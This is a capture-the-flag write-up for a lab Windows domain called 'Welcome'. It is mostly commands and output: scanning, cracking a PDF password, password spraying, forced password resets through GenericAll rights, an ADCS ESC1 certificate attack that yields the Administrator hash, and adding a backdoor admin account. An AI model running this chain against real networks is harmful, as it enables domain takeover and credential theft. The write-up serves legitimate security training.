# Welcome

Created by: Wallhid3r
Project: Hacksmarter

# Initial Access

```bash
e.hills:Il0vemyj0b2025!
```

# Enumeration

## Nmap

```bash
──(kli㉿wallhid3r)-[~/hsm/welcome]
└─$ nmap -sT -sV 10.0.31.154 -o scanTcp.txt         
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 21:02 +0100
Stats: 0:00:24 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 92.31% done; ETC: 21:02 (0:00:01 remaining)
Nmap scan report for 10.0.31.154
Host is up (0.13s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-17 20:02:23Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 55.99 seconds
                                                                                            
```

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome]
└─$ nxc smb 10.0.31.154 -u 'e.hills' -p 'Il0vemyj0b2025!' --shares                                                
SMB         10.0.31.154     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.31.154     445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025! 
SMB         10.0.31.154     445    DC01             [*] Enumerated shares
SMB         10.0.31.154     445    DC01             Share           Permissions     Type       Remark
SMB         10.0.31.154     445    DC01             -----           -----------     ----       ------
SMB         10.0.31.154     445    DC01             ADMIN$                          DISKTREE   Remote Admin
SMB         10.0.31.154     445    DC01             C$                              DISKTREE   Default share
SMB         10.0.31.154     445    DC01             Human Resources READ            DISKTREE   
SMB         10.0.31.154     445    DC01             IPC$            READ            IPC        Remote IPC
SMB         10.0.31.154     445    DC01             NETLOGON        READ            DISKTREE   Logon server share 
SMB         10.0.31.154     445    DC01             SYSVOL          READ            DISKTREE   Logon server share 
                                                                                                                      
```

SMB CLIENT HUMAN RESOURCES HAVE :

![image.png](image.png)

```bash
┌──(venv)─(kli㉿wallhid3r)-[~/hsm/welcome/smb]
└─$ pdf2john 'Welcome Start Guide.pdf' 
$pdf$4*4*128*-1060*1*16*fc591b1749ad08498b60ce3a81947b8c*32*9abeeb4695a10ac7b5e6558d39ee8c8300000000000000000000000000000000*32*e3e7eecc056a1ca2a2b0298352b0970f96ff1503022a1146e322e2f215dfd6be

```

## john

```bash
john hash.txt /usr/share/wordlists/rockyou.txt

humanresources

```

![image.png](image%201.png)

```bash
Welcome2025!@
```

## users export

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome/smb]
└─$ nxc smb  10.0.31.154 -u 'e.hills' -p 'Il0vemyj0b2025!' --users-export users.txt
┌──(kli㉿wallhid3r)-[~/hsm/welcome/smb]
└─$ cat users.txt            
Administrator
Guest
krbtgt
e.hills
j.crickets
e.blanch
i.park
j.johnson
a.harris
svc_ca
svc_web
             
```

## Temporary password spraying

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome/smb]
└─$ nxc smb  10.0.31.154 -u users.txt -p 'Welcome2025!@' --continue-on-success 

SMB         10.0.31.154     445    DC01             [+] WELCOME.local\a.harris:Welcome2025!@ 
```

```bash
a.harris:Welcome2025!@ 
```

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome]
└─$ evil-winrm -i 10.0.31.154 -u 'a.harris' -p 'Welcome2025!@' 
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\a.harris\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\a.harris\Desktop> ls

    Directory: C:\Users\a.harris\Desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         9/13/2025   8:48 PM             32 user.txt

*Evil-WinRM* PS C:\Users\a.harris\Desktop> type user.txt

```

![image.png](image%202.png)

![image.png](image%203.png)

GenericAll have priviledges to change password of I.Park..

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome/smb]
└─$ nxc smb 10.0.31.154 -u 'a.harris' -p 'Welcome2025!@' -M change-password -o USER=i.park  NEWPASS=Hacksmarter123!
SMB         10.0.31.154     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.31.154     445    DC01             [+] WELCOME.local\a.harris:Welcome2025!@ 
CHANGE-P... 10.0.31.154     445    DC01             [+] Successfully changed password for i.park

```

```bash
i.park:Hacksmarter123!
```

![image.png](image%204.png)

![image.png](image%205.png)

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome/smb]
└─$ nxc smb 10.0.31.154 -u 'i.park' -p 'Hacksmarter123!' -M change-password -o USER=svc_ca  NEWPASS=Hacksmarter123!
SMB         10.0.31.154     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.31.154     445    DC01             [+] WELCOME.local\i.park:Hacksmarter123! 
CHANGE-P... 10.0.31.154     445    DC01             [+] Successfully changed password for svc_ca
                                                                                                   
```

```bash
svc_ca:Hacksmarter123!
```

![image.png](image%206.png)

## Finding vulnerable templates by `certipy-ad`

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome/smb]
└─$ certipy-ad find -target 10.0.31.154 -u 'svc_ca' -p 'Hacksmarter123!' -vulnerable
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 17 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'WELCOME-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'WELCOME-CA'
[*] Checking web enrollment for CA 'WELCOME-CA' @ 'DC01.WELCOME.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20261217214647_Certipy.txt'
[*] Wrote text output to '20261217214647_Certipy.txt'
[*] Saving JSON output to '20261217214647_Certipy.json'
[*] Wrote JSON output to '20261217214647_Certipy.json'
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/welcome/smb]
└─$ cat 20261217214647_Certipy.txt                                                  
Certificate Authorities
  0
    CA Name                             : WELCOME-CA
    DNS Name                            : DC01.WELCOME.local
    Certificate Subject                 : CN=WELCOME-CA, DC=WELCOME, DC=local
    Certificate Serial Number           : 6E7A025A45F4E6A14E1F08B77737AFD9
    Certificate Validity Start          : 2025-09-13 16:39:33+00:00
    Certificate Validity End            : 2030-09-13 16:49:33+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : WELCOME.LOCAL\Administrators
      Access Rights
        ManageCa                        : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        ManageCertificates              : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Enroll                          : WELCOME.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : Welcome-Template
    Display Name                        : Welcome-Template
    Certificate Authorities             : WELCOME-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : PublishToDs
    Extended Key Usage                  : Server Authentication
                                          Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-09-14T03:12:52+00:00
    Template Last Modified              : 2025-10-30T02:19:35+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : WELCOME.LOCAL\svc ca
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : WELCOME.LOCAL\Administrator
        Full Control Principals         : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Owner Principals          : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Dacl Principals           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Property Enroll           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : WELCOME.LOCAL\svc ca
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
      ESC17                             : Enrollee supplies subject and template allows server authentication.
    [*] Remarks
      ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.

```

## PFX saving

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome]
└─$ certipy req -u "svc_ca@welcome.local" -p 'Hacksmarter123!' -dc-ip "10.0.31.154" -target "DC01.welcome.local" -ca "welcome-ca" -template "welcome-template" 
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate without identity
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'svc_ca.pfx'
[*] Wrote certificate and private key to 'svc_ca.pfx'
                                                         
```

Imported custom module to ‘nxc’

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome]
└─$ nxc ldap 10.0.31.154 -u 'svc_ca' -p 'Hacksmarter123!' -M adcs_exploit -o AUTO=True 
LDAP        10.0.31.154     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never) 
LDAP        10.0.31.154     389    DC01             [+] WELCOME.local\svc_ca:Hacksmarter123! 
ADCS_EXP... 10.0.31.154     389    DC01             [*] Enumerating AD CS...
ADCS_EXP... 10.0.31.154     389    DC01             [*] [CMD] certipy find -u 'svc_ca@WELCOME.local' -dc-ip 10.0.31.154 -vulnerable -enabled -stdout

ADCS_EXP... 10.0.31.154     389    DC01             Find results saved to /home/kli/hsm/welcome/adcs_find_WELCOME.local_20261217_223258.json
ADCS_EXP... 10.0.31.154     389    DC01             [*] Find results also saved to /home/kli/.nxc/loot/adcs_find_WELCOME.local_20261217_223258.json
ADCS_EXP... 10.0.31.154     389    DC01             [*] CA server FQDN from LDAP: DC01.WELCOME.local
ADCS_EXP... 10.0.31.154     389    DC01             [*] [CMD] DNS A query for DC01.WELCOME.local via DC (10.0.31.154)
ADCS_EXP... 10.0.31.154     389    DC01             Resolved via DC DNS: DC01.WELCOME.local → 10.0.31.154
ADCS_EXP... 10.0.31.154     389    DC01             [*] DC01.WELCOME.local already in /etc/hosts (10.0.31.154)
ADCS_EXP... 10.0.31.154     389    DC01             [*] ADCS server is on the DC (DC01.WELCOME.local → 10.0.31.154)
ADCS_EXP... 10.0.31.154     389    DC01             [*] Querying CA configuration via RRP on 10.0.31.154...
  [CMD] RRP connection to 10.0.31.154 (Remote Registry)
  EditFlags = 0x11014e — SAN flag not set (ESC6 not present)
  CA permissions checked — no ManageCA/ManageCertificates for current user
  InterfaceFlags = 0x641 — encryption enforced (ESC11 not present)
  Request disposition: Issue (auto-approve)
  [CMD] LDAP query for PKI object ACLs (ESC5)
  [CMD] RRP connection to DC (10.0.31.154) for StrongCertificateBindingEnforcement
ADCS_EXP... 10.0.31.154     389    DC01             ESC10: StrongCertificateBindingEnforcement not set (defaults to Compatibility mode)
  [CMD] LDAP query for altSecurityIdentities (ESC14)
  No altSecurityIdentities mappings found (ESC14 check clean)
ADCS_EXP... 10.0.31.154     389    DC01             [*] Found 34 certificate templates on server
ADCS_EXP... 10.0.31.154     389    DC01             [*] Enumerating privileged users...
ADCS_EXP... 10.0.31.154     389    DC01             [*] [CMD] LDAP query: (&(objectClass=group)(distinguishedName=CN=Domain Admins,CN=Users,...)) → member

  CA: WELCOME-CA (DC01.WELCOME.local)
  CA Vulnerabilities: ESC10

  Vulnerable Templates (1):
    [1] Welcome-Template (ESC1, ESC17)
        enrollable by: WELCOME.LOCAL\svc ca

  Privileged Users:
    Administrators: Domain Admins, Enterprise Admins, Administrator

  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  FINDING: ESC1 — Enrollee Supplies Subject + Client Auth
  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    CA Name:         WELCOME-CA
    Template:        Welcome-Template
    Enabled:         True
    Enrollment:      WELCOME.LOCAL\svc ca
    Client Auth:     True
    Supplies Subj:   True (attacker chooses SAN/UPN)
    Approval:        Not Required
    Signatures:      None Required
    Schema Ver:      2
    Detail:          Enrollee supplies subject and template allows client authentication.
  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  Victim: Administrator

ADCS_EXP... 10.0.31.154     389    DC01             Exploiting ESC1 (with SID): template=Welcome-Template ca=WELCOME-CA victim=Administrator
ADCS_EXP... 10.0.31.154     389    DC01             [*] [CMD] certipy req -u 'svc_ca@WELCOME.local' -ca WELCOME-CA -template Welcome-Template -upn Administrator@WELCOME.local -sid S-1-5-21-141921413-1529318470-1830575104-500 -target 10.0.31.154
ADCS_EXP... 10.0.31.154     389    DC01             Certificate saved to Administrator.pfx
ADCS_EXP... 10.0.31.154     389    DC01             [*] [CMD] certipy auth -pfx Administrator.pfx -dc-ip 10.0.31.154 -domain WELCOME.local
ADCS_EXP... 10.0.31.154     389    DC01             [*] Credential cache saved to administrator.ccache

  Pwn3d! — Administrator NT hash: 0cf1b799460a39c852068b7c0574677a
    nxc smb 10.0.31.154 -u Administrator -H 0cf1b799460a39c852068b7c0574677a

```

```bash
┌──(kli㉿wallhid3r)-[~/hsm/welcome]
└─$ certipy auth -pfx Administrator.pfx -dc-ip 10.0.31.154 -domain WELCOME.local -ldap-shell
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@WELCOME.local'
[*]     SAN URL SID: 'S-1-5-21-141921413-1529318470-1830575104-500'
[*] Connecting to 'ldaps://10.0.31.154:636'
[*] Authenticated to '10.0.31.154' as: 'u:WELCOME\\Administrator'
Type help for list of commands

# whoami
u:WELCOME\Administrator

# 

```

```bash
# whoami
u:WELCOME\Administrator

# add_user tyler 
Attempting to create user in: %s CN=Users,DC=WELCOME,DC=local
Adding new user with username: tyler and password: *r3Z3!\TA)9WyiU result: OK

# add_user_to_group tyler Administrators
Adding user: tyler to group Administrators result: OK

```

```bash
──(kli㉿wallhid3r)-[~/hsm/welcome]
└─$ evil-winrm -i 10.0.31.154 -u 'tyler' -p '*r3Z3!\TA)9WyiU'              
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\tyler\Documents> ls
*Evil-WinRM* PS C:\Users\tyler\Documents> cd ..
*Evil-WinRM* PS C:\Users\tyler> cd ..
*Evil-WinRM* PS C:\Users> cd "C:/Users/Administrator/"
*Evil-WinRM* PS C:\Users\Administrator> ls

    Directory: C:\Users\Administrator

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-r---         9/13/2025   9:24 AM                3D Objects
d-r---         9/13/2025   9:24 AM                Contacts
d-r---         9/13/2025   8:23 PM                Desktop
d-r---         9/13/2025   9:24 AM                Documents
d-r---         12/7/2026  11:20 AM                Downloads
d-r---         9/13/2025   9:24 AM                Favorites
d-r---         9/13/2025   9:24 AM                Links
d-r---         9/13/2025   9:24 AM                Music
d-r---         9/13/2025   9:24 AM                Pictures
d-r---         9/13/2025   9:24 AM                Saved Games
d-r---         9/13/2025   9:24 AM                Searches
d-r---         9/13/2025   9:24 AM                Videos

*Evil-WinRM* PS C:\Users\Administrator> cd "C:/Users/Administrator/Desktop/"
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls

    Directory: C:\Users\Administrator\Desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         9/13/2025   5:47 PM             32 root.txt

*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
blablabla
*Evil-WinRM* PS C:\Users\Administrator\Desktop> 

```